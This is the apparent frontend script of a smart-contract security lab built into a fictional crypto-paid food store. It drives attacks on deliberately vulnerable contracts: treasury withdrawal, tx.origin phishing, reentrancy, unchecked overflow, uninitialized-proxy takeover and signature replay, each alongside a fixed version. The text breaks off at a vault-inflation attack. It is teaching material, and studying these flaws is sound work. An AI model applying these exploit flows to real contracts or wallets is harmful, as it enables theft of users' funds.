// Front da loja ficticia. So textContent/atributos: nada de innerHTML com dados (a busca vulneravel
// reflete o termo no HTML do servidor; este arquivo nao agrava isso).
const $ = (id) => document.getElementById(id);
const el = (tag, props = {}, ...kids) => { const n = Object.assign(document.createElement(tag), props); n.append(...kids); return n; };
const api = (path, body) => fetch(path, body ? { method: 'POST', body: JSON.stringify(body) } : undefined).then(async (r) => ({ ok: r.ok, data: await r.json() }));
let orderId = null;
let order = null;     // ultimo pedido criado (payTo, totalWei)
const eth = (units) => (units / 100).toFixed(2); // 1 unidade do catalogo = 0.01 ETH
let catalog = [];     // restaurantes (com pratos)
let activeCat = 'todos';

// ---- avisos e tema
function toast(msg) {
  const box = $('toasts'); if (!box) return;
  const t = el('div', { className: 'toast', textContent: msg }); box.append(t);
  setTimeout(() => t.remove(), 2600);
}
const saved = localStorage.getItem('theme'); if (saved) document.documentElement.dataset.theme = saved;
if ($('theme')) $('theme').onclick = () => {
  const dark = (document.documentElement.dataset.theme ?? (matchMedia('(prefers-color-scheme: dark)').matches ? 'dark' : 'light')) === 'dark';
  document.documentElement.dataset.theme = dark ? 'light' : 'dark'; localStorage.setItem('theme', dark ? 'light' : 'dark');
};

// ---- carrinho
async function refreshCart() {
  if (!$('cart')) return;
  const { data } = await api('/api/cart');
  const items = data.items.map((i) => {
    const minus = el('button', { textContent: '−', ariaLabel: `menos ${i.name}` });
    const plus = el('button', { textContent: '+', ariaLabel: `mais ${i.name}` });
    minus.onclick = () => setQty(i.id, i.qty - 1); plus.onclick = () => setQty(i.id, i.qty + 1);
    return el('li', {}, el('img', { src: `/img/${i.id}.svg`, alt: '' }),
      el('div', {}, el('div', { textContent: i.name }), el('span', { className: 'qty' }, minus, el('b', { textContent: String(i.qty) }), plus)),
      el('div', { className: 'line-price', textContent: `${eth(i.price * i.qty)} ETH` }));
  });
  $('cart').replaceChildren(...(items.length ? items : [el('p', { className: 'cart-empty', textContent: 'Seu carrinho está vazio.' })]));
  $('cart-total').textContent = eth(data.total);
}
async function add(dishId) {
  const { ok, data } = await api('/api/cart', { dishId, qty: 1 });
  toast(ok ? 'Adicionado ao carrinho 🛒' : `Erro: ${data.error}`); await refreshCart();
}
async function setQty(dishId, qty) { await api('/api/cart/set', { dishId, qty: Math.max(0, Math.min(20, qty)) }); await refreshCart(); }
document.addEventListener('click', (e) => { if (e.target.classList?.contains('add')) add(e.target.dataset.id); });

// ---- catalogo (so na pagina principal)
function dishCard(d) {
  const b = el('button', { className: 'add', textContent: 'Adicionar' }); b.dataset.id = d.id;
  return el('li', { className: 'dish' }, el('img', { src: `/img/${d.id}.svg`, alt: d.name, loading: 'lazy' }),
    el('div', { className: 'body' }, el('b', { textContent: d.name }), el('span', { className: 'desc', textContent: d.desc }), el('span', { className: 'price', textContent: `${eth(d.price)} ETH` })), b);
}
function renderMenu() {
  const q = ($('q')?.value ?? '').trim().toLowerCase();
  const sections = catalog
    .filter((r) => activeCat === 'todos' || r.category === activeCat)
    .map((r) => {
      const dishes = r.dishes.filter((d) => !q || `${d.name} ${d.desc} ${r.name}`.toLowerCase().includes(q));
      if (!dishes.length) return null;
      const sec = el('section', { className: 'restaurant' },
        el('div', { className: 'r-head' }, el('img', { src: `/img/${r.id}.svg`, alt: r.name }),
          el('div', {}, el('h3', { textContent: r.name }), el('div', { className: 'meta', textContent: `⭐ ${r.rating} · ${r.eta}` }), el('div', { className: 'meta', textContent: r.tagline }))),
        el('ul', { className: 'grid' }, ...dishes.map(dishCard)));
      sec.style.setProperty('--hue', r.hue); // via CSSOM: nao e bloqueado por CSP
      return sec;
    }).filter(Boolean);
  $('menu').replaceChildren(...(sections.length ? sections : [el('p', { className: 'empty', textContent: 'Nenhum prato encontrado.' })]));
}
async function renderOrders() {
  if (!$('orders')) return;
  const { data } = await api('/api/my-orders');
  $('orders').replaceChildren(...(data.length
    ? data.map((o) => el('li', {}, el('span', { textContent: `#${o.id} · ${eth(o.total)} ETH` }), el('span', { className: `tag ${o.status === 'pago' ? 'pago' : ''}`, textContent: o.status === 'pago' ? 'pago' : 'aguardando' })))
    : [el('li', { textContent: 'Nenhum pedido ainda.' })]));
}
function track() { // acompanhamento SIMULADO: so anima as etapas no navegador
  $('tracker').hidden = false; $('tracker-note').hidden = false;
  [...$('tracker').children].forEach((li, i) => { li.classList.remove('done'); setTimeout(() => li.classList.add('done'), 600 + i * 1800); });
}

if ($('menu')) {
  Promise.all([api('/api/restaurants'), api('/api/categories')]).then(([r, c]) => {
    catalog = r.data;
    $('categories').replaceChildren(...[{ id: 'todos', name: 'Todos', emoji: '✨' }, ...c.data].map((k) => {
      const b = el('button', { className: `chip${k.id === 'todos' ? ' active' : ''}`, type: 'button', textContent: `${k.emoji} ${k.name}` });
      b.onclick = () => { activeCat = k.id; [...$('categories').children].forEach((x) => x.classList.toggle('active', x === b)); renderMenu(); };
      return b;
    }));
    renderMenu();
  });
  $('q').addEventListener('input', renderMenu); // filtra enquanto digita; Enter/Buscar abre /search
  $('checkout').onclick = async () => {
    if (cfg.payment === 'chain' && !wallet) { toast('Conecte uma carteira antes de finalizar'); return; }
    const { ok, data } = await api('/api/checkout', { payer: wallet?.address });
    $('payment').hidden = false;
    if (!ok) { $('status').className = 'err'; $('status').textContent = data.error; return; }
    order = data; orderId = data.orderId;
    $('order-id').textContent = data.orderId; $('amount').textContent = data.totalEth;
    $('pay-to').textContent = data.payTo ?? '(modo mock)';
    $('status').className = ''; $('status').textContent = ''; $('tracker').hidden = true; $('tracker-note').hidden = true;
    toast(`Pedido #${data.orderId} criado`); refreshCart(); renderOrders();
  };
  const submitHash = async (txHash) => {
    const { ok, data } = await api(`/api/orders/${orderId}/pay`, { txHash });
    $('status').className = ok ? 'ok' : 'err';
    $('status').textContent = ok ? 'Pedido pago' : `Falhou: ${data.error}`;
    if (ok) { toast('Pagamento confirmado 🎉'); track(); renderOrders(); refreshTreasury(); }
  };
  $('pay-manual').onclick = () => submitHash($('txhash').value.trim());
  $('pay').onclick = async () => {
    if (!order?.payTo || !wallet) { toast('Crie o pedido e conecte uma carteira'); return; }
    try {
      $('status').className = ''; $('status').textContent = 'Assine a transação na carteira…';
      const hash = await wallet.send({ to: order.payTo, data: DEPOSIT, value: '0x' + BigInt(order.totalWei).toString(16) });
      $('status').textContent = 'Aguardando o bloco…'; await waitReceipt(hash);
      await submitHash(hash); refreshBalance();
    } catch (e) { $('status').className = 'err'; $('status').textContent = `Cancelado/erro: ${e.message}`; }
  };
  renderOrders();
}
refreshCart();

// ---- carteira (MetaMask ou gerada no navegador), modo e tesouraria
const DEPOSIT = '0xd0e30db0', WITHDRAW_ALL = '0x853828b6', CLAIM_REWARD = '0xb88a802f';
let cfg = { payment: 'mock', mode: 'fixed' }, wallet = null;
const fmtEth = (wei) => (Number(BigInt(wei) / 10n ** 12n) / 1e6).toString();
const short = (a) => `${a.slice(0, 8)}…${a.slice(-6)}`;
// Leituras sempre pelo proxy da loja (sem CORS); assinatura fica na carteira.
const rpc = async (method, params = []) => {
  const j = await (await fetch('/api/rpc', { method: 'POST', body: JSON.stringify({ jsonrpc: '2.0', id: 1, method, params }) })).json();
  if (j.error) throw new Error(j.error.message);
  return j.result;
};
function log(msg, cls = '') { const l = $('log'); if (l) l.prepend(el('div', { className: cls, textContent: `[${new Date().toLocaleTimeString()}] ${msg}` })); }
async function waitReceipt(hash, out = log) {
  for (let i = 0; i < 40; i++) {
    const r = await rpc('eth_getTransactionReceipt', [hash]);
    if (r) { out(`Tx ${r.status === '0x1' ? 'SUCESSO' : 'REVERTIDA'} (bloco ${parseInt(r.blockNumber, 16)})`, r.status === '0x1' ? 'ok' : 'err'); return r; }
    await new Promise((ok) => setTimeout(ok, 1500));
  }
  throw new Error('sem recibo ainda; confira no Dora');
}
async function refreshBalance() { if (wallet) $('bal').textContent = fmtEth(await rpc('eth_getBalance', [wallet.address, 'latest'])); }
async function refreshTreasury() {
  if (!$('row-vulnerable') || cfg.payment !== 'chain') return;
  const t = await (await fetch('/api/treasury')).json();
  for (const [k, name] of [['vulnerable', 'UnprotectedTreasury'], ['fixed', 'UnprotectedTreasuryFixed']]) {
    const row = $('row-' + k), x = t[k];
    const mine = wallet && x.owner.toLowerCase() === wallet.address.toLowerCase() ? ' (você)' : '';
    row.replaceChildren(...[`${k === cfg.mode ? '▶ ' : ''}${name}`, short(x.owner) + mine, x.balanceEth].map((c) => el('td', { textContent: c })));
  }
}
function setWallet(w) { wallet = w; $('acct').textContent = w.address; refreshBalance().catch(() => {}); refreshTreasury(); loadPhishing(); refreshPhishing(); refreshReentrancy(); refreshLab(); log(`Carteira: ${w.address}`, 'ok'); }
async function connectMM() {
  if (!window.ethereum) return toast('MetaMask não encontrado neste navegador');
  const chainId = '0x' + cfg.chainId.toString(16);
  // Sempre re-adiciona: a porta do RPC muda quando a rede e recriada (evita "Internal JSON-RPC error").
  try { await window.ethereum.request({ method: 'wallet_addEthereumChain', params: [{ chainId, chainName: 'Lab Real', rpcUrls: [cfg.rpc], nativeCurrency: { name: 'ETH', symbol: 'ETH', decimals: 18 } }] }); }
  catch (e) { log(`Não deu para atualizar a rede (${e.message}). No MetaMask: Redes → "Lab Real" → excluir, e conecte de novo.`, 'err'); }
  await window.ethereum.request({ method: 'wallet_switchEthereumChain', params: [{ chainId }] });
  const [address] = await window.ethereum.request({ method: 'eth_requestAccounts' });
  setWallet({ kind: 'mm', address, send: (tx) => window.ethereum.request({ method: 'eth_sendTransaction', params: [{ from: address, ...tx }] }) });
}
async function useGenerated() {
  const saved = sessionStorage.getItem('genkey'); // so nesta aba; chave de laboratorio, sem valor real
  const w = saved ? new ethers.Wallet(saved) : ethers.Wallet.createRandom();
  sessionStorage.setItem('genkey', w.privateKey);
  const provider = new ethers.JsonRpcProvider(`${location.origin}/api/rpc`, Number(cfg.chainId), { staticNetwork: true, batchMaxCount: 1, cacheTimeout: -1 });
  const signer = w.connect(provider);
  const { data } = await api('/api/faucet', { address: w.address });
  log(data.funded ? 'Faucet: +5 ETH' : 'Faucet: já tem saldo');
  setWallet({ kind: 'gen', address: w.address, send: async (tx) => (await signer.sendTransaction({ to: tx.to, data: tx.data, value: tx.value ?? 0, gasLimit: tx.gas ?? 200000 })).hash });
}
async function attack() {
  if (!wallet) return toast('Conecte uma carteira');
  const to = cfg.treasuries[cfg.mode];
  try {
    log(`Simulando withdrawAll() em ${cfg.mode === 'vulnerable' ? 'UnprotectedTreasury' : 'UnprotectedTreasuryFixed'} (eth_call)…`);
    try { await rpc('eth_call', [{ from: wallet.address, to, data: WITHDRAW_ALL }, 'latest']); log('Simulação: passaria.', 'ok'); }
    catch (e) { log(`Simulação: REVERTE (${e.message})`, 'err'); }
    // gas fixo: mesmo se reverter, a tx e minerada e o fracasso aparece no explorador
    const hash = await wallet.send({ to, data: WITHDRAW_ALL, gas: '0x30d40' });
    log(`Tx enviada: ${hash}`); await waitReceipt(hash);
  } catch (e) { log(`Cancelado/erro: ${e.message}`, 'err'); }
  refreshBalance().catch(() => {}); refreshTreasury();
}

// ---- phishing via tx.origin: "produtos gratis" cuja isca drena a carteira-vitima que a
// propria carteira do visitante acabou de implantar (e dona dela), reproduzindo o golpe de
// sites falsos de airdrop/mint gratis.
let phishing = { wallet: null, attacker: null };
const phishKey = () => `phish:${wallet?.address}:${cfg.mode}`;
function loadPhishing() { phishing = (wallet && JSON.parse(sessionStorage.getItem(phishKey()) ?? 'null')) || { wallet: null, attacker: null }; }
function savePhishing() { if (wallet) sessionStorage.setItem(phishKey(), JSON.stringify(phishing)); }
function plog(msg, cls = '') { const l = $('phishing-log'); if (l) l.prepend(el('div', { className: cls, textContent: `[${new Date().toLocaleTimeString()}] ${msg}` })); }
async function refreshPhishing() {
  if (!$('row-phishing-wallet') || cfg.payment !== 'chain') return;
  if (!phishing.wallet || !phishing.attacker) {
    $('row-phishing-wallet').replaceChildren(...['carteira-vítima', '—', 'clique em "Ativar simulação"'].map((c) => el('td', { textContent: c })));
    $('row-phishing-attacker').replaceChildren(...['atacante', '—', '—'].map((c) => el('td', { textContent: c })));
    return;
  }
  const r = await (await fetch(`/api/phishing/status?wallet=${phishing.wallet}&attacker=${phishing.attacker}`)).json();
  $('row-phishing-wallet').replaceChildren(...['carteira-vítima (eu)', short(r.wallet.address), r.wallet.balanceEth].map((c) => el('td', { textContent: c })));
  $('row-phishing-attacker').replaceChildren(...['atacante', short(r.attacker.address), r.attacker.balanceEth].map((c) => el('td', { textContent: c })));
}
async function preparePhishingVictim() {
  if (!wallet) return toast('Conecte uma carteira');
  loadPhishing();
  if (phishing.wallet && phishing.attacker) { plog('Simulação já ativa para esta carteira/modo.'); return refreshPhishing(); }
  try {
    const name = cfg.mode === 'vulnerable' ? 'TxOriginWallet' : 'TxOriginWalletFixed';
    plog(`Implantando ${name} com a sua carteira (você vira o dono/a dona)…`);
    const { abi, bytecode } = await (await fetch(`/api/phishing/artifact/${name}`)).json();
    const factory = new ethers.ContractFactory(abi, bytecode);
    const value = ethers.parseEther('1');
    const deployTx = await factory.getDeployTransaction({ value });
    const hash = await wallet.send({ data: deployTx.data, value: '0x' + value.toString(16) });
    plog(`Tx de deploy enviada: ${hash}`);
    const receipt = await waitReceipt(hash, plog);
    phishing.wallet = receipt.contractAddress;
    plog(`Carteira-vítima implantada em ${phishing.wallet} (1 ETH).`, 'ok');
    plog('Implantando a isca (PhishingAttacker)…');
    const { data } = await api('/api/phishing/bait', { wallet: phishing.wallet });
    phishing.attacker = data.attacker;
    plog(`Isca pronta em ${phishing.attacker}. Clique em "Resgatar grátis".`, 'ok');
    savePhishing();
  } catch (e) { plog(`Erro: ${e.message}`, 'err'); }
  refreshPhishing();
}
async function claimFreeProduct() {
  if (!wallet) return toast('Conecte uma carteira');
  loadPhishing();
  if (!phishing.wallet || !phishing.attacker) return toast('Clique antes em "Ativar simulação"');
  try {
    if (BigInt(await rpc('eth_getBalance', [phishing.wallet, 'latest'])) === 0n) {
      phishing = { wallet: null, attacker: null }; savePhishing(); refreshPhishing();
      return plog('A carteira-vítima já está vazia (drenada antes). Clique em "Ativar simulação" para criar outra.', 'err');
    }
    plog('Simulando claimReward() (eth_call)…');
    try { await rpc('eth_call', [{ from: wallet.address, to: phishing.attacker, data: CLAIM_REWARD }, 'latest']); plog('Simulação: passaria.', 'ok'); }
    catch (e) { plog(`Simulação: REVERTE (${e.message})`, 'err'); }
    const hash = await wallet.send({ to: phishing.attacker, data: CLAIM_REWARD, gas: '0x30d40' });
    plog(`Tx enviada: ${hash}`); await waitReceipt(hash, plog);
  } catch (e) { plog(`Cancelado/erro: ${e.message}`, 'err'); }
  refreshBalance().catch(() => {}); refreshPhishing();
}

// ---- reentrancia: o cofre ja existe fixo (desde o Deploy.s.sol); a sua carteira implanta um
// contrato atacante apontando pra ele e assina attack() -- o deposito+saque recursivo e feito
// pelo proprio atacante dentro de UMA transacao.
// Atacante SEMPRE novo a cada clique (nao reaproveitado): reentryCount em ReentrancyAttacker.sol
// e um contador do CONTRATO, nao e resetado por chamada de attack() -- reusar um atacante ja
// usado deixaria pouca ou nenhuma reentrada sobrando no 2o clique em diante.
let lastAttacker = null;
function rlog(msg, cls = '') { const l = $('reentrancy-log'); if (l) l.prepend(el('div', { className: cls, textContent: `[${new Date().toLocaleTimeString()}] ${msg}` })); }
async function refreshReentrancy() {
  if (!$('row-reentrancy-vault') || cfg.payment !== 'chain') return;
  const vault = cfg.vaults[cfg.mode];
  const qs = lastAttacker ? `?vault=${vault}&attacker=${lastAttacker}` : `?vault=${vault}`;
  const r = await (await fetch(`/api/reentrancy/status${qs}`)).json();
  $('row-reentrancy-vault').replaceChildren(...['cofre', short(r.vault.address), r.vault.balanceEth].map((c) => el('td', { textContent: c })));
  $('row-reentrancy-attacker').replaceChildren(...['atacante (eu)', r.attacker ? short(r.attacker.address) : '—', r.attacker ? r.attacker.balanceEth : 'clique em "Atacar"'].map((c) => el('td', { textContent: c })));
}
async function attackReentrancy() {
  if (!wallet) return toast('Conecte uma carteira');
  try {
    const vault = cfg.vaults[cfg.mode];
    rlog(`Implantando um ReentrancyAttacker novo apontando para o cofre ${short(vault)}…`);
    const { abi, bytecode } = await (await fetch('/api/reentrancy/artifact/ReentrancyAttacker')).json();
    const factory = new ethers.ContractFactory(abi, bytecode);
    const deployTx = await factory.getDeployTransaction(vault);
    const deployHash = await wallet.send({ data: deployTx.data });
    rlog(`Tx de deploy enviada: ${deployHash}`);
    const receipt = await waitReceipt(deployHash, rlog);
    lastAttacker = receipt.contractAddress;
    rlog(`Atacante implantado em ${lastAttacker}.`, 'ok');

    rlog('Chamando attack() com 1 ETH (deposita e já dispara o 1º saque; receive() reentra sozinho enquanto o cofre deixar)…');
    const iface = new ethers.Interface(abi);
    const data = iface.encodeFunctionData('attack');
    const value = ethers.parseEther('1');
    const hash = await wallet.send({ to: lastAttacker, data, value: '0x' + value.toString(16), gas: '0x7a1200' });
    rlog(`Tx enviada: ${hash}`); await waitReceipt(hash, rlog);
  } catch (e) { rlog(`Cancelado/erro: ${e.message}`, 'err'); }
  refreshBalance().catch(() => {}); refreshReentrancy();
}

// ---- ataques 4 a 12: um card generico por ataque, dirigido pela tabela ATTACKS.
// rows() devolve [quem, endereco, valor] por linha; steps[] sao os botoes (run recebe o log do card).
// Alvos que "se gastam" sao criados de novo por execucao; os fixos vem de cfg.lab (Deploy.s.sol).
const callData = (abi, fn, args = []) => new ethers.Interface(abi).encodeFunctionData(fn, args);
const readUint = async (to, abi, fn, args = []) => BigInt(await rpc('eth_call', [{ to, data: callData(abi, fn, args) }, 'latest']));
// simula (eth_call), mostra o motivo do revert e envia com gas fixo: a tx e minerada mesmo revertendo
async function simulateAndSend(to, data, log, gas = '0x30d40') {
  try { await rpc('eth_call', [{ from: wallet.address, to, data }, 'latest']); log('Simulação (eth_call): passaria.', 'ok'); }
  catch (e) { log(`Simulação (eth_call): REVERTE → ${e.message}`, 'err'); }
  const hash = await wallet.send({ to, data, gas });
  log(`Tx enviada: ${hash}`); return waitReceipt(hash, log);
}
// POST nas rotas /api/lab/*: o 404 generico do servidor significa "servidor anterior a esta rota" (rotas ficam na memoria; o front e relido a cada requisicao)
async function labApi(path, body) {
  const { ok, data } = await api(path, body);
  if (!ok && data.error === 'nao encontrado') throw new Error(`a rota ${path} não existe neste servidor: reinicie a loja (ela foi iniciada antes desta rota ser adicionada).`);
  return data;
}
// implanta, com a carteira do visitante, um artefato da lista fechada do servidor
async function deployArtifact(file, name, args = [], value, log) {
  const res = await fetch(`/api/lab/artifact/${file}/${name}`), a = await res.json().catch(() => ({}));
  if (!a.abi) throw new Error(`artefato ${file}/${name} indisponível (HTTP ${res.status}). Reinicie a loja: a rota /api/lab/artifact é nova e o servidor em execução é anterior a ela.`);
  const tx = await new ethers.ContractFactory(a.abi, a.bytecode).getDeployTransaction(...args);
  const hash = await wallet.send({ data: tx.data, value: value ? '0x' + value.toString(16) : undefined, gas: '0x4c4b40' });
  return (await waitReceipt(hash, log)).contractAddress;
}
const FLASH_ABI = ['function attack(uint256)', 'function poolBalance() view returns (uint256)', 'function getSpotPrice() view returns (uint256)'];
const LEND_ABI = ['function depositCollateral(uint256)', 'function borrow(uint256)', 'function collateralOf(address) view returns (uint256)', 'function debtOf(address) view returns (uint256)', 'function isLiquidatable(address) view returns (bool)', 'function collateralValue(address) view returns (uint256)'];
const PRICE_ABI = ['function price() view returns (uint256)'];
const GOV_ABI = ['function propose(address) returns (uint256)', 'function quorum() view returns (uint256)'];
const ATK_GOV_ABI = ['function attack(uint256,uint256)'];
const RO_ABI = ['function deposit() payable', 'function shares(address) view returns (uint256)', 'function price() view returns (uint256)', 'function registerDebt(uint256)', 'function debt(address) view returns (uint256)', 'function collateralValue(address) view returns (uint256)', 'function liquidated(address) view returns (bool)', 'function attack(address) payable'];
const lab = {}; // estado por ataque (so memoria da aba)
const BATCH_ABI = ['function batchTransfer(address[] receivers, uint256 value)', 'function balanceOf(address) view returns (uint256)'];
const HALF = 2n ** 255n;
const REPLAY_ABI = ['function withdraw(address to, uint256 amount, bytes sig)', 'function nonce() view returns (uint256)'];
const VAULT_ABI = ['function deposit(uint256,address) returns (uint256)', 'function totalAssets() view returns (uint256)', 'function totalSupply() view returns (uint256)', 'function balanceOf(address) view returns (uint256)'];
const TOKEN_ABI = ['function approve(address,uint256) returns (bool)', 'function balanceOf(address) view returns (uint256)'];
const TOKEN_D = 10n ** 22n, EVE_START = TOKEN_D + 1n; // 10.000 TKN (18 casas); a Eve comeca com 10.000 TKN + 1 unidade
const fmtTok = (v) => (Number(v / 10n ** 12n) / 1e6).toString();
const PROXY_ABI = ['function initialize(address)', 'function sweep(address)', 'function owner() view returns (address)'];
const ATTACKS = {
  overflow: {
    title: '🔢 Overflow em unchecked (batchTransfer)',
    text: 'O token calcula o total do lote com `unchecked`: receptores × valor. Com 2 receptores e valor 2^255, o total é 2^256, que estoura e vira 0. O `require(saldo >= 0)` passa mesmo com saldo zero e cada receptor ganha 2^255 do nada. Na versão corrigida a conta é checada e a transação reverte (Panic 0x11). Atenção: o saldo criado é de token (um número no armazenamento do contrato), não ETH: nenhum ETH se move e as wallets continuam com 0 ETH. O prejuízo real só aparece se o token valer algo (listado num AMM ou aceito como colateral), quando o atacante o vende e leva o dinheiro dos outros.',
    target: () => cfg.lab?.unchecked?.[cfg.mode],
    async rows() {
      const t = this.target(); if (!t) return [['token', '—', 'sem alvo: reimplante os contratos (./lab/lab.sh)']];
      const bal = async (a) => { const v = await readUint(t, BATCH_ABI, 'balanceOf', [a]); return v === HALF ? '2^255 (criado do nada)' : v.toString(); };
      return [['token', short(t), cfg.mode === 'vulnerable' ? 'UncheckedBatchToken' : 'UncheckedBatchTokenFixed'],
        ['meu saldo', short(wallet?.address ?? '0x' + '0'.repeat(40)), wallet ? await bal(wallet.address) : '—'],
        ['receptor 1 do último ataque', lab.overflow ? short(lab.overflow[0]) : '—', lab.overflow ? await bal(lab.overflow[0]) : 'clique em "Atacar"']];
    },
    steps: [{ label: 'Atacar: batchTransfer([r1, r2], 2^255) sem ter saldo', async run(log) {
      const t = this.target(); if (!t) throw new Error('alvo não implantado: reimplante os contratos (./lab/lab.sh)');
      const receivers = [ethers.Wallet.createRandom().address, ethers.Wallet.createRandom().address]; // novos a cada clique: balanceOf += valor tambem e checado
      lab.overflow = receivers;
      log('Meu saldo no token é 0. Mando um lote de 2 receptores com 2^255 cada.');
      if (cfg.mode === 'vulnerable') {
        log('Conta do contrato: total = 2 × 2^255 = 2^256, que não cabe em uint256 e vira 0 dentro do `unchecked`.');
        log('Depois, require(0 >= 0) passa e balanceOf[eu] -= 0. Cada receptor recebe 2^255 sem que ninguém perca nada.');
      } else log('Versão corrigida: o total é calculado sem `unchecked`, então 2 × 2^255 estoura e o próprio Solidity (0.8+) reverte.');
      const r = await simulateAndSend(t, callData(BATCH_ABI, 'batchTransfer', [receivers, HALF]), log);
      log(r.status === '0x1' ? 'Explorado: tokens criados do nada.' : 'Bloqueado: a aritmética checada reverteu (Panic 0x11: overflow).', r.status === '0x1' ? 'err' : 'ok');
    } }],
  },
  proxy: {
    title: '🧩 Proxy não inicializado',
    text: 'Contratos upgradeable não têm construtor: a configuração (quem é o dono) é feita por initialize(), uma tx separada. Se o proxy é implantado e initialize() ainda não foi chamado, qualquer um pode chamá-la primeiro, virar dono e sacar tudo. Na versão corrigida o proxy inicializa dentro do próprio deploy (atômico) e initialize() não roda de novo.',
    async rows() {
      const p = lab.proxy?.mode === cfg.mode ? lab.proxy.addr : null, atk = cfg.lab?.attacker;
      if (!p || !atk) return [['proxy', '—', 'clique em "Implantar o proxy"']];
      const [bal, owner, atkBal] = await Promise.all([rpc('eth_getBalance', [p, 'latest']), rpc('eth_call', [{ to: p, data: callData(PROXY_ABI, 'owner') }, 'latest']), rpc('eth_getBalance', [atk, 'latest'])]);
      const own = '0x' + owner.slice(-40), is = (a) => a && own.toLowerCase() === a.toLowerCase();
      const who = /^0x0+$/.test(own) ? 'ninguém (não inicializado)' : is(wallet?.address) ? 'eu' : is(atk) ? 'ATACANTE' : short(own);
      return [['proxy', short(p), `${fmtEth(bal)} ETH`], ['dono (owner)', short(own), who], ['atacante (conta #9)', short(atk), `${fmtEth(atkBal)} ETH`]];
    },
    steps: [{ label: 'Implantar o proxy com 1 ETH (eu sou o dev)', async run(log) {
      const V = cfg.mode === 'vulnerable', one = ethers.parseEther('1');
      const deploy = (file, name, args, value) => deployArtifact(file, name, args, value, log);
      const file = V ? 'UninitializedProxy' : 'UninitializedProxyFixed';
      log(`Implantando a lógica (${V ? 'VaultLogic' : 'VaultLogicFixed'})…`);
      const logic = await deploy(file, V ? 'VaultLogic' : 'VaultLogicFixed');
      let proxy;
      if (V) {
        log('Implantando o proxy com 1 ETH. O dev ainda NÃO chamou initialize(): owner = 0x0 e a janela está aberta.');
        proxy = await deploy(file, 'VaultProxy', [logic], one);
      } else {
        log('Implantando o proxy já com initialize(eu) dentro do construtor: não existe janela entre deploy e init.');
        proxy = await deploy(file, 'VaultProxyFixed', [logic, callData(PROXY_ABI, 'initialize', [wallet.address])]);
        log('Enviando 1 ETH para o proxy (já com dono).');
        await waitReceipt(await wallet.send({ to: proxy, value: '0x' + one.toString(16), gas: '0x30d40' }), log);
      }
      lab.proxy = { addr: proxy, mode: cfg.mode };
      log(`Proxy pronto em ${proxy}. Agora clique em "Atacante".`, 'ok');
    } }, { label: 'Atacante (conta #9): initialize(eu) + sweep(eu)', async run(log) {
      if (lab.proxy?.mode !== cfg.mode) throw new Error('implante o proxy antes (e no modo atual)');
      log('A conta #9 chama initialize(atacante) no proxy: se passar, ela vira o dono. Depois chama sweep() para levar o ETH.');
      const data = await labApi('/api/lab/proxy/attack', { proxy: lab.proxy.addr });
      for (const step of ['initialize', 'sweep']) log(`${step}(): ${data[step].ok ? 'PASSOU' : 'REVERTEU'}${data[step].reason ? ` (simulação: ${data[step].reason})` : ''}`, data[step].ok ? 'err' : 'ok');
      log(data.sweep.ok ? 'Explorado: o atacante virou dono do proxy e levou o ETH.' : 'Bloqueado: initialize() não roda de novo e sweep() exige o dono.', data.sweep.ok ? 'err' : 'ok');
    } }],
  },
  replay: {
    title: '🔁 Replay de assinatura (saque autorizado por assinatura)',
    text: 'O cofre paga quem apresentar uma assinatura do signer sobre (destinatário, valor). No cofre vulnerável o hash assinado não tem nonce, chainId nem endereço do cofre: a mesma assinatura vale para sempre e pode ser reenviada quantas vezes quiser até esvaziar o cofre. No corrigido o hash inclui o nonce do cofre, que sobe a cada saque, então a assinatura só vale uma vez.',
    async rows() {
      const r = lab.replay?.mode === cfg.mode ? lab.replay : null;
      if (!r) return [['cofre', '—', 'clique em "Criar cofre e pedir autorização"']];
      const [vb, mb] = await Promise.all([rpc('eth_getBalance', [r.vault, 'latest']), rpc('eth_getBalance', [wallet.address, 'latest'])]);
      const rows = [['cofre', short(r.vault), `${fmtEth(vb)} ETH`], ['eu', short(wallet.address), `${fmtEth(mb)} ETH`], ['saques com a mesma assinatura', short(r.sig.slice(0, 42)), `${r.used} aceito(s) de ${r.tries} tentativa(s)`]];
      if (r.mode === 'fixed') rows.push(['nonce do cofre', short(r.vault), (await readUint(r.vault, REPLAY_ABI, 'nonce')).toString()]);
      return rows;
    },
    async useSig(log) { // reenvia a MESMA assinatura; devolve true se o cofre pagou
      const r = lab.replay; if (r?.mode !== cfg.mode) throw new Error('crie o cofre e peça a autorização antes (no modo atual)');
      r.tries++;
      const rec = await simulateAndSend(r.vault, callData(REPLAY_ABI, 'withdraw', [wallet.address, r.amountWei, r.sig]), log, '0x30d40');
      const ok = rec.status === '0x1'; if (ok) r.used++;
      const msg = ok ? (r.tries === 1 ? `Saque #1 PAGO (0,5 ETH): uso legítimo da autorização.` : `Saque #${r.tries} PAGO (0,5 ETH) com a MESMA assinatura: replay aceito.`)
        : cfg.mode === 'fixed' ? `Saque #${r.tries} RECUSADO: a assinatura já foi consumida (o nonce do cofre mudou, o hash assinado não bate mais).`
        : `Saque #${r.tries} RECUSADO: o cofre ficou sem saldo. A assinatura continuaria válida para sempre.`;
      log(msg, ok && r.tries > 1 ? 'err' : 'ok');
      return ok;
    },
    steps: [{ label: 'Criar cofre (5 ETH) e pedir 1 autorização assinada de 0,5 ETH', async run(log) {
      log('O servidor cria um cofre novo (5 ETH) e a conta #6 (signer) assina UMA autorização: "pagar 0,5 ETH a mim".');
      const v = await labApi('/api/lab/replay/new', {});
      if (!v.vault) throw new Error(v.error ?? 'não foi possível criar o cofre (reinicie a loja?)');
      const a = await labApi('/api/lab/replay/sign', { vault: v.vault, to: wallet.address });
      if (!a.sig) throw new Error(a.error ?? 'sem assinatura');
      lab.replay = { vault: v.vault, mode: cfg.mode, sig: a.sig, amountWei: a.amountWei, used: 0, tries: 0 };
      log(`Cofre ${v.vault}. Assinatura: ${a.sig.slice(0, 22)}…`, 'ok');
      log(cfg.mode === 'vulnerable' ? 'Hash assinado = keccak256(destinatário, valor): sem nonce, sem chainId, sem endereço do cofre.' : `Hash assinado = keccak256(chainId, cofre, destinatário, valor, nonce=${a.nonce}).`);
    } }, { label: 'Usar a assinatura (clique várias vezes)', async run(log) { await this.useSig(log); } },
    { label: 'Replay: repetir a mesma assinatura até esvaziar (máx. 12)', async run(log) {
      for (let i = 0; i < 12; i++) { if (!(await this.useSig(log))) break; }
    } }],
  },
  vault: {
    title: '🏦 Inflação do primeiro depositor (vault de cotas)',
